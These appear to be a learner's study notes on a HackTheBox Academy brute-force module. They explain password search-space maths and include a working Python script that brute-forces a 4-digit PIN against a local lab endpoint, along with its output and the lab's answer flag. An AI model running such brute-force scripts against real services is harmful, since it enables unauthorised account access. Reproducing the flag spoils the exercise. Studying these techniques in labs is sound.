# Brute Force Attacks: Study Notes

> Source: HTB Academy, Login Brute Forcing (Brute Force Attacks)
> Status: first pass. See the "To Work On" section at the bottom.

---

## 1. The Core Formula

```
Possible Combinations = Character Set Size ^ Password Length
```

- Every extra character, or every extra character type added to the set, **exponentially** grows the search space.
- This is the mathematical reason length and complexity matter so much.

---

## 2. Scenarios: Length and Character Set vs. Search Space

| Scenario | Length | Character Set | Possible Combinations |
|---|---|---|---|
| Short and Simple | 6 | Lowercase (a-z) | 26^6 = **308,915,776** |
| Longer but Still Simple | 8 | Lowercase (a-z) | 26^8 = **208,827,064,576** |
| Adding Complexity | 8 | Lower + Upper (a-z, A-Z) | 52^8 = **53,459,728,531,456** |
| Maximum Complexity | 12 | Lower + Upper + numbers + symbols | 94^12 = **475,920,493,781,698,549,504** |

**Takeaway:** a small increase in length or character-set size causes a huge jump in combinations, making brute forcing far more time-consuming.

---

## 3. Compute Power Matters Too

Search space size is only half the story. Cracking time also depends on **how fast the attacker can try guesses**:

- More GPUs, CPUs, or cloud compute = more guesses per second.
- A password that would take years on one machine could fall much faster on a distributed, high-performance setup.

### Example comparison (from the module)

| System | Speed | Example Result |
|---|---|---|
| **Basic Computer** | ~1 million passwords/second | 8-char password (letters + digits) ≈ **6.92 years** to crack |
| **Supercomputer** | ~1 trillion passwords/second | 12-char password (all ASCII) still ≈ **15,000 years** to crack |

**Takeaway:** even extreme compute power hits a wall against sufficiently long, complex passwords. Length/complexity still wins against raw speed.

---

## 4. Hands-On: Cracking a 4-Digit PIN

### Scenario
- Target app generates a random 4-digit PIN.
- Exposes a `/pin` endpoint that accepts a PIN as a query parameter.
- Correct PIN → success message + flag. Wrong PIN → error.
- Search space here is small: PINs 0000–9999 (**10,000 combinations**), so brute force is trivial.

### Script: `pin-solver.py`

```python
import requests

ip = "127.0.0.1"  # Change this to your instance IP address
port = 1234       # Change this to your instance port number

# Try every possible 4-digit PIN (from 0000 to 9999)
for pin in range(10000):
    formatted_pin = f"{pin:04d}"  # Convert the number to a 4-digit string (e.g., 7 becomes "0007")
    print(f"Attempted PIN: {formatted_pin}")

    # Send the request to the server
    response = requests.get(f"http://{ip}:{port}/pin?pin={formatted_pin}")

    # Check if the server responds with success and the flag is found
    if response.ok and 'flag' in response.json():  # .ok means status code is 200 (success)
        print(f"Correct PIN found: {formatted_pin}")
        print(f"Flag: {response.json()['flag']}")
        break
```

### How it works
1. Loops through every integer `0` to `9999`.
2. Formats each as a **4-digit string** (`f"{pin:04d}"`) e.g. `7` → `"0007"`.
3. Sends a `GET` request to `/pin` with the candidate as a query parameter.
4. Checks `response.ok` (status 200) **and** that `'flag'` is in the JSON body.
5. On match: prints the correct PIN and the flag, then breaks the loop.

### Example output
```
Attempted PIN: 4049
Attempted PIN: 4050
Attempted PIN: 4051
Attempted PIN: 4052
Correct PIN found: 4053
Flag: HTB{...}
```

### Usage
- Update `ip` and `port` to match the target instance.
- Run with: `python pin-solver.py`

---

## 5. Key Terms (Glossary)

- **Search space**: the full set of possible combinations an attacker must try
- **Character set**: pool of characters usable in each password position (e.g. a-z, A-Z, 0-9, symbols)
- **Query parameter**: a value passed in a URL (e.g. `?pin=4053`)
- **`response.ok`**: shorthand for an HTTP status code in the 200–299 range (success)
- **Flag**: the proof-of-exploitation string returned by a target in CTF/lab environments

---

## 6. To Work On

- [ ] Run `pin-solver.py` against the HTB lab instance and capture the flag
- [ ] Modify the script to measure and print requests/second achieved
- [ ] Add a delay/retry handler in case of rate limiting (observe how the server responds)
- [ ] Try the same logic against a password field instead of a PIN (small wordlist) to compare
- [ ] Calculate by hand: time to brute-force all 10,000 PINs at different requests/second rates
- [ ] Review `requests.get()` docs — query params, timeouts, error handling

## 7. My Notes

Question 1
After successfully brute-forcing the PIN, what is the full flag the script returns?

> nano pin-solver.py
> python3 pin-solver.py
answer:HTB{Brut3_F0rc3_1s_P0w3rfu1}
